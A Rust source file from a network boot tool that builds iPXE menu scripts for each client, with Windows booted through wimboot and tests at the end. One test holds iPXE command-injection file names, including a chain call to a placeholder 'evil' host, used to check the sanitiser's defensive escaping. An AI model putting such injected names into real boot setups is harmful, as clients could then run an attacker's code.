//! The iPXE boot menu, generated per client.
//!
//! Text menu only: bootyard never changes the console's graphics mode, so the
//! operating system starts with the firmware's own mode (changing it is what
//! leaves some UEFI machines with a squashed or garbled display).

use std::collections::BTreeSet;
use std::fmt::Write;

use percent_encoding::{AsciiSet, NON_ALPHANUMERIC, utf8_percent_encode};

use crate::arch::Arch;
use crate::catalog::Image;

/// An image as the menu shows it.
pub struct MenuItem {
    pub image: Image,
    /// `Ok(description)` if it boots on this client, `Err(reason)` if not.
    pub state: Result<String, String>,
    /// Windows Setup/PE: booted with wimboot instead of sanboot.
    pub windows: bool,
    /// The menu section it is listed under.
    pub section: Section,
}

/// Menu sections, in the order they are shown.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Section {
    Linux,
    Windows,
    Tools,
    Other,
}

impl Section {
    fn title(self) -> &'static str {
        match self {
            Section::Linux => "Linux",
            Section::Windows => "Windows",
            Section::Tools => "Tools",
            Section::Other => "Other",
        }
    }

    /// Rescue and disk tools go under Tools, other Linux images under Linux.
    pub fn for_linux(file_name: &str) -> Section {
        let n = file_name.to_ascii_lowercase();
        const TOOLS: [&str; 9] = [
            "rescue",
            "gparted",
            "clonezilla",
            "memtest",
            "hirens",
            "shredos",
            "rescuezilla",
            "partedmagic",
            "boot-repair",
        ];
        if TOOLS.iter().any(|t| n.contains(t)) {
            Section::Tools
        } else {
            Section::Linux
        }
    }
}

/// A readable name from an ISO file name: `linuxmint-22.2-cinnamon-64bit.iso`
/// becomes "Linux Mint 22.2 Cinnamon". Architecture, language, media and
/// build-hash parts are left out.
pub fn friendly_name(file_name: &str) -> String {
    let stem = file_name
        .strip_suffix(".iso")
        .or_else(|| file_name.strip_suffix(".ISO"))
        .unwrap_or(file_name);
    let words: Vec<&str> = stem
        .split(['-', '_', ' '])
        .filter(|w| !w.is_empty())
        .collect();
    let mut out: Vec<String> = Vec::new();
    for (i, w) in words.iter().enumerate() {
        let l = w.to_ascii_lowercase();
        let drop = matches!(
            l.as_str(),
            "amd64" | "x86" | "64" | "x64" | "x86_64" | "64bit" | "32bit" | "i386" | "i686"
                | "arm64" | "aarch64" | "dvd" | "cd" | "iso" | "hybrid" | "live"
        ) || (i < 2 && matches!(l.as_str(), "en" | "us" | "gb"))
            // Build hashes (f6b14814), dates (250609) and kernel tags (linux612).
            || (l.len() >= 6 && l.chars().all(|c| c.is_ascii_hexdigit()) && l.chars().any(|c| c.is_ascii_alphabetic()))
            || (l.len() == 6 && l.chars().all(|c| c.is_ascii_digit()))
            || (l.starts_with("linux") && l.len() > 5 && l[5..].chars().all(|c| c.is_ascii_digit()));
        if drop {
            continue;
        }
        let pretty = match l.as_str() {
            "linuxmint" => "Linux Mint".to_string(),
            "systemrescue" | "systemrescuecd" => "SystemRescue".into(),
            "iot" => "IoT".into(),
            "ltsc" | "lts" | "kde" | "xfce" | "lxqt" => l.to_ascii_uppercase(),
            "opensuse" => "openSUSE".into(),
            "popos" | "pop" if i == 0 => "Pop!_OS".into(),
            _ if l.chars().next().is_some_and(|c| c.is_ascii_digit()) => (*w).to_string(),
            _ => {
                let mut c = l.chars();
                match c.next() {
                    Some(f) => f.to_ascii_uppercase().to_string() + c.as_str(),
                    None => String::new(),
                }
            }
        };
        out.push(pretty);
    }
    if out.is_empty() {
        stem.to_string()
    } else {
        out.join(" ")
    }
}

/// Colours for iPXE's text console (the 8 basic colours; the signed iPXE has
/// no framebuffer console): black background, cyan accents, the selected
/// entry black on cyan, like bootyard's admin UI.
/// The BIOS build has no `cpair`; it keeps iPXE's own colours.
const THEME: &str = "cpair --foreground 7 --background 0 0 ||\n\
cpair --foreground 7 --background 0 1 ||\n\
cpair --foreground 0 --background 6 2 ||\n\
cpair --foreground 6 --background 0 3 ||\n";

/// Longest name shown (iPXE squeezes repeated spaces, so there are no
/// columns to align).
const NAME_COLS: usize = 58;

/// Characters escaped in URL paths (keep `/`, `-`, `.`, `_`, `~`).
const PATH: &AsciiSet = &NON_ALPHANUMERIC
    .remove(b'/')
    .remove(b'-')
    .remove(b'.')
    .remove(b'_')
    .remove(b'~');

pub fn url_path(rel: &str) -> String {
    utf8_percent_encode(rel, PATH).to_string()
}

/// Text safe for an iPXE script line. iPXE expands `${...}` anywhere,
/// splits on spaces and treats `;`, `&&`, `||` and `#` as syntax, so only
/// letters, digits, spaces and plain punctuation pass; anything else
/// becomes `_` (a file named `x ; goto iso3 ;.iso` must not run commands).
fn text(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_alphanumeric() || " ._-+()[],@=~".contains(c) {
                c
            } else {
                '_'
            }
        })
        .collect()
}

pub struct MenuInput<'a> {
    pub base: &'a str,
    pub mac: &'a str,
    pub arch: Option<Arch>,
    pub items: &'a [MenuItem],
    pub timeout_secs: u32,
    pub default: &'a str,
    /// An answer file is configured (Windows unattended install).
    pub unattend: bool,
}

/// Small script that restarts the request with the client's details.
pub fn bootstrap(base: &str) -> String {
    format!(
        "#!ipxe\nchain {base}/boot.ipxe?mac=${{net0/mac:hexhyp}}&buildarch=${{buildarch}}&platform=${{platform}}&version=${{version:uristring}}&sb=${{efi/SecureBoot:hex}} || shell\n"
    )
}

/// While booting is paused in the admin UI: back to the firmware, which
/// tries its next boot device.
pub fn paused() -> String {
    "#!ipxe\necho bootyard: the boot service is paused\nsleep 3\nexit\n".into()
}

/// Sent to an iPXE that isn't bootyard's pinned build (for example the
/// old iPXE in a network card's option ROM): load ours first, so every client
/// runs the same, current iPXE (older 32-bit builds truncate HTTP offsets
/// past 4 GB, which breaks large ISOs).
pub fn upgrade(base: &str, arch: Arch) -> String {
    let file = if arch == Arch::Bios {
        "undionly.kpxe"
    } else {
        "ipxe.efi"
    };
    format!(
        "#!ipxe\nimgfetch {base}/event?stage=upgrade&mac=${{net0/mac:hexhyp}} ||\nchain --autofree {base}/loader/{}/{file} || shell\n",
        arch.dir()
    )
}

pub fn render(m: &MenuInput) -> String {
    let mut s = String::from("#!ipxe\n");
    let ev = |stage: &str, extra: &str| {
        format!(
            "imgfetch --name byt-event {}/event?stage={stage}&mac={}{extra} && imgfree byt-event ||\n",
            m.base, m.mac
        )
    };
    s.push_str(&ev("menu", ""));
    s.push_str(THEME);
    let server = m
        .base
        .trim_start_matches("http://")
        .trim_start_matches("https://")
        .split([':', '/'])
        .next()
        .unwrap_or("");
    let folders: BTreeSet<&str> = m
        .items
        .iter()
        .flat_map(|i| ancestors(i.image.folder()))
        .filter(|f| !f.is_empty())
        .collect();
    let folders: Vec<&str> = folders.into_iter().collect();
    let folder_label = |f: &str| {
        folders
            .iter()
            .position(|x| *x == f)
            .map(|i| format!("dir{i}"))
    };

    let default_label = m
        .items
        .iter()
        .position(|i| i.image.rel == m.default && i.state.is_ok())
        .map(|i| format!("iso{i}"))
        .unwrap_or_else(|| "local".into());
    let timeout = if m.timeout_secs == 0 {
        String::new()
    } else {
        format!(" --timeout {}", u64::from(m.timeout_secs) * 1000)
    };

    // One menu per folder; the top level is "top".
    let mut menus: Vec<(&str, String)> = vec![("", "top".into())];
    for f in &folders {
        menus.push((f, folder_label(f).unwrap()));
    }
    for (folder, label) in &menus {
        let _ = writeln!(s, ":{label}");
        let arch = m.arch.map(|a| format!("  -  {a}")).unwrap_or_default();
        let title = if folder.is_empty() {
            format!("bootyard  -  {server}{arch}")
        } else {
            format!("bootyard  /  {folder}")
        };
        let _ = writeln!(s, "menu {}", text(&title));
        let _ = writeln!(s, "item --gap");
        if !folder.is_empty() {
            let parent = folder.rsplit_once('/').map_or("", |(p, _)| p);
            let up = if parent.is_empty() {
                "top".to_string()
            } else {
                folder_label(parent).unwrap()
            };
            let _ = writeln!(s, "item --key b {up} < Back  (B)");
        }
        let subs: Vec<&&str> = folders.iter().filter(|x| parent_of(x) == *folder).collect();
        let here: Vec<(usize, &MenuItem)> = m
            .items
            .iter()
            .enumerate()
            .filter(|(_, it)| it.image.folder() == *folder)
            .collect();
        let mut sections: Vec<Section> = here.iter().map(|(_, it)| it.section).collect();
        sections.sort();
        sections.dedup();
        for sec in sections {
            let _ = writeln!(s, "item --gap {}", sec.title().to_ascii_uppercase());
            for (i, it) in here.iter().filter(|(_, it)| it.section == sec) {
                let name = clip(&text(&friendly_name(it.image.name())), NAME_COLS);
                match &it.state {
                    Ok(_) => {
                        let _ = writeln!(s, "item iso{i} {name} ({})", size(it.image.size));
                    }
                    // Listed so it can be found; choosing it says why it
                    // can't start here.
                    Err(why) => {
                        let _ = writeln!(s, "item no{i} {name} [{}]", text(why));
                    }
                }
            }
        }
        if !subs.is_empty() {
            let _ = writeln!(s, "item --gap FOLDERS");
            for sub in subs {
                let name = sub.rsplit('/').next().unwrap_or(sub);
                let _ = writeln!(s, "item {} {}/", folder_label(sub).unwrap(), text(name));
            }
        }
        let _ = writeln!(s, "item --gap");
        let _ = writeln!(s, "item --key d local Boot from disk  (D)");
        let _ = writeln!(s, "item --key s shell iPXE shell  (S)");
        let _ = writeln!(s, "item --gap");
        let hint = if folder.is_empty() && m.timeout_secs > 0 {
            format!(
                "Starts the highlighted entry in {} s.  Up/Down and Enter to choose.",
                m.timeout_secs
            )
        } else {
            "Up/Down and Enter to choose.".to_string()
        };
        let _ = writeln!(s, "item --gap {hint}");
        let default = if folder.is_empty() {
            default_label.as_str()
        } else {
            "local"
        };
        let t = if folder.is_empty() {
            timeout.as_str()
        } else {
            ""
        };
        let _ = writeln!(s, "choose --default {default}{t} target || goto local");
        let _ = writeln!(s, "goto ${{target}}");
    }
    for (i, it) in m.items.iter().enumerate() {
        if let Err(why) = &it.state {
            let _ = writeln!(s, ":no{i}");
            let _ = writeln!(
                s,
                "echo {} can't start on this machine: {}.",
                text(&friendly_name(it.image.name())),
                text(why)
            );
            let _ = writeln!(
                s,
                "prompt --timeout 8000 Press any key to return to the menu ||"
            );
            let _ = writeln!(s, "goto top");
            continue;
        }
        let img = &it.image;
        let _ = writeln!(s, ":iso{i}");
        s.push_str(&ev("boot", &format!("&iso={}", url_path(&img.rel))));
        if it.windows {
            // wimboot (Microsoft-signed) with the files it needs, read
            // straight from the ISO, plus bootyard's agent and its settings.
            // Each file is named twice: `--name` for UEFI (wimboot reads the
            // images by name) and the trailing argument for BIOS (iPXE puts
            // that name on the CPIO archive it hands to wimboot).
            let dir = m.arch.unwrap_or(Arch::X64Efi).dir();
            let rel = url_path(&img.rel);
            // On BIOS iPXE hands wimboot every registered image as one CPIO
            // archive; earlier scripts would be in it as raw data.
            let _ = writeln!(s, "imgfree");
            let _ = writeln!(
                s,
                "echo Starting Windows Setup from {}: loading Windows PE (boot.wim is the large one)...",
                text(img.name())
            );
            let _ = writeln!(s, "kernel {}/loader/{dir}/wimboot || goto failed", m.base);
            for name in ["bootmgr", "BCD", "boot.sdi"] {
                let _ = writeln!(
                    s,
                    "initrd --name {name} {}/win/{name}/{rel} {name} ||",
                    m.base
                );
            }
            for name in ["winpeshl.ini", "bootyard.ini"] {
                let _ = writeln!(
                    s,
                    "initrd --name {name} {}/win/{name}/{rel}?mac={} {name} || goto failed",
                    m.base, m.mac
                );
            }
            let _ = writeln!(
                s,
                "initrd --name yard-agent.exe {}/win/yard-agent.exe/{rel} yard-agent.exe || goto failed",
                m.base
            );
            if m.unattend {
                let _ = writeln!(
                    s,
                    "initrd --name autounattend.xml {}/win/autounattend.xml/{rel} autounattend.xml || goto failed",
                    m.base
                );
            }
            let _ = writeln!(
                s,
                "initrd --name boot.wim {}/win/boot.wim/{rel} boot.wim || goto failed",
                m.base
            );
            let _ = writeln!(s, "boot || goto failed");
            continue;
        }
        let _ = writeln!(
            s,
            "sanboot --no-describe {}/iso/{} || goto failed",
            m.base,
            url_path(&img.rel)
        );
    }
    s.push_str(":local\n");
    s.push_str(&ev("local", ""));
    if m.arch == Some(Arch::Bios) {
        s.push_str("sanboot --no-describe --drive 0x80 || exit\n");
    } else {
        // Back to the firmware, which tries the next boot option.
        s.push_str("exit\n");
    }
    s.push_str(":shell\nshell\ngoto top\n");
    s.push_str(":failed\n");
    s.push_str(&ev("failed", ""));
    s.push_str("echo Boot failed.\nprompt --timeout 10000 Press any key to return to the menu ||\ngoto top\n");
    s
}

/// `s` cut to `n` characters with "..." if longer.
fn clip(s: &str, n: usize) -> String {
    if s.chars().count() > n {
        let mut t: String = s.chars().take(n.saturating_sub(3)).collect();
        t.push_str("...");
        t
    } else {
        s.to_string()
    }
}

fn parent_of(f: &str) -> &str {
    f.rsplit_once('/').map_or("", |(p, _)| p)
}

fn ancestors(f: &str) -> Vec<&str> {
    let mut v = Vec::new();
    let mut cur = f;
    while !cur.is_empty() {
        v.push(cur);
        cur = parent_of(cur);
    }
    v
}

fn size(b: u64) -> String {
    let gb = b as f64 / 1e9;
    if gb >= 1.0 {
        format!("{gb:.1} GB")
    } else {
        format!("{:.0} MB", b as f64 / 1e6)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn imgs() -> Vec<MenuItem> {
        let ok = |rel: &str, size| MenuItem {
            image: Image {
                rel: rel.into(),
                size,
            },
            state: Ok("Linux".into()),
            windows: rel.starts_with("win"),
            section: if rel.starts_with("win") {
                Section::Windows
            } else {
                Section::Linux
            },
        };
        vec![
            ok("Linux/Ubuntu/ubuntu 26.04.iso", 6_500_000_000),
            ok("Linux/mint.iso", 3_000_000_000),
            ok("win$11.iso", 5_100_000_000),
            MenuItem {
                image: Image {
                    rel: "arm.iso".into(),
                    size: 1_000_000_000,
                },
                state: Err("ARM64 only".into()),
                windows: false,
                section: Section::Linux,
            },
        ]
    }

    #[test]
    fn menu_structure() {
        let images = imgs();
        let s = render(&MenuInput {
            base: "http://10.99.0.1",
            mac: "bc-24-11-1f-be-79",
            arch: Some(Arch::X64Efi),
            items: &images,
            timeout_secs: 5,
            default: "Linux/mint.iso",
            unattend: false,
        });
        assert!(s.starts_with("#!ipxe\n"));
        assert!(s.contains(":top\nmenu bootyard  -  10.99.0.1  -  UEFI x64\n"));
        assert!(s.contains("item dir0 Linux/"));
        assert!(s.contains("item dir1 Ubuntu/"));
        // Dark theme, sections, hotkey for the disk.
        assert!(s.contains("cpair --foreground 0 --background 6 2 ||\n"));
        assert!(s.contains("item --gap WINDOWS\n") && s.contains("item --gap FOLDERS\n"));
        assert!(s.contains("item --key d local Boot from disk  (D)"));
        assert!(s.contains("item --gap Starts the highlighted entry in 5 s."));
        assert!(s.contains("choose --default iso1 --timeout 5000 target"));
        assert!(s.contains(
            "sanboot --no-describe http://10.99.0.1/iso/Linux/Ubuntu/ubuntu%2026.04.iso"
        ));
        // `$` never reaches the script as text, only percent-encoded.
        assert!(s.contains("item iso2 Win_11 (5.1 GB)"), "{s}");
        // Windows images boot through wimboot.
        assert!(
            s.contains("imgfree\necho Starting Windows Setup from win_11.iso: loading Windows PE")
        );
        assert!(s.contains("...\nkernel http://10.99.0.1/loader/x64/wimboot"));
        // No answer file configured: not requested (iPXE would print an error).
        assert!(!s.contains("autounattend.xml"));
        // Progress events don't leave images behind.
        assert!(s.contains("imgfetch --name byt-event http://10.99.0.1/event?stage=menu"));
        assert!(s.contains("&& imgfree byt-event ||"));
        assert!(s.contains(
            "initrd --name boot.wim http://10.99.0.1/win/boot.wim/win%2411.iso boot.wim "
        ));
        assert!(s.contains("initrd --name bootyard.ini http://10.99.0.1/win/bootyard.ini/win%2411.iso?mac=bc-24-11-1f-be-79 bootyard.ini "));
        assert!(s.contains(":local\n") && s.contains("\nexit\n"));
        // Images that can't boot here are shown, not selectable.
        assert!(s.contains("item no3 Arm [ARM64 only]"));
        assert!(
            !s.contains(":iso3\n")
                && s.contains(":no3\necho Arm can't start on this machine: ARM64 only.")
        );
        // No graphics mode changes.
        assert!(!s.contains("console"));
        // Every goto/choose target exists.
        for line in s.lines() {
            if let Some(t) = line.strip_prefix("goto ").or(line.strip_prefix("item "))
                && !t.starts_with('$')
                && !t.starts_with("--")
            {
                let label = t.split_whitespace().next().unwrap();
                assert!(
                    s.contains(&format!("\n:{label}\n")),
                    "missing label {label}"
                );
            }
        }
    }

    #[test]
    fn friendly_names() {
        for (file, want) in [
            (
                "en-us_windows_11_iot_enterprise_ltsc_2024_x64_dvd_f6b14814.iso",
                "Windows 11 IoT Enterprise LTSC 2024",
            ),
            (
                "kali-linux-2026.1-installer-amd64.iso",
                "Kali Linux 2026.1 Installer",
            ),
            (
                "linuxmint-22.2-cinnamon-64bit.iso",
                "Linux Mint 22.2 Cinnamon",
            ),
            (
                "manjaro-cinnamon-25.0.3-250609-linux612.iso",
                "Manjaro Cinnamon 25.0.3",
            ),
            ("systemrescue-13.03-remote.iso", "SystemRescue 13.03 Remote"),
            ("ubuntu-26.04-desktop-amd64.iso", "Ubuntu 26.04 Desktop"),
            ("x64.iso", "x64"),
        ] {
            assert_eq!(friendly_name(file), want, "{file}");
        }
        assert_eq!(Section::for_linux("systemrescue-13.03.iso"), Section::Tools);
        assert_eq!(Section::for_linux("ubuntu.iso"), Section::Linux);
        assert_eq!(clip("abcdef", 5), "ab...");
        assert_eq!(clip("ab", 4), "ab");
    }

    #[test]
    fn names_cannot_inject_ipxe_commands() {
        for evil in [
            "x ; goto iso3 ;.iso",
            "a && chain http://evil/x.iso",
            "b || shell.iso",
            "c #x.iso",
            "d ${net0/mac}.iso",
        ] {
            let images = vec![MenuItem {
                image: Image {
                    rel: format!("dir; goto x/{evil}"),
                    size: 1,
                },
                state: Ok("Linux".into()),
                windows: false,
                section: Section::Linux,
            }];
            let s = render(&MenuInput {
                base: "http://10.99.0.1",
                mac: "m",
                arch: Some(Arch::X64Efi),
                items: &images,
                timeout_secs: 5,
                default: "local",
                unattend: false,
            });
            for line in s
                .lines()
                .filter(|l| l.starts_with("item ") || l.starts_with("menu "))
            {
                for tok in [";", "&&", "||", "#", "$"] {
                    assert!(!line.contains(tok), "{tok:?} in {line:?}");
                }
            }
        }
    }

    #[test]
    fn bios_local_boot_and_default_fallback() {
        let images = imgs();
        let s = render(&MenuInput {
            base: "http://10.99.0.1",
            mac: "x",
            arch: Some(Arch::Bios),
            items: &images,
            timeout_secs: 0,
            default: "nope.iso",
            unattend: false,
        });
        assert!(s.contains("sanboot --no-describe --drive 0x80 || exit"));
        assert!(s.contains("choose --default local target"));
    }
}
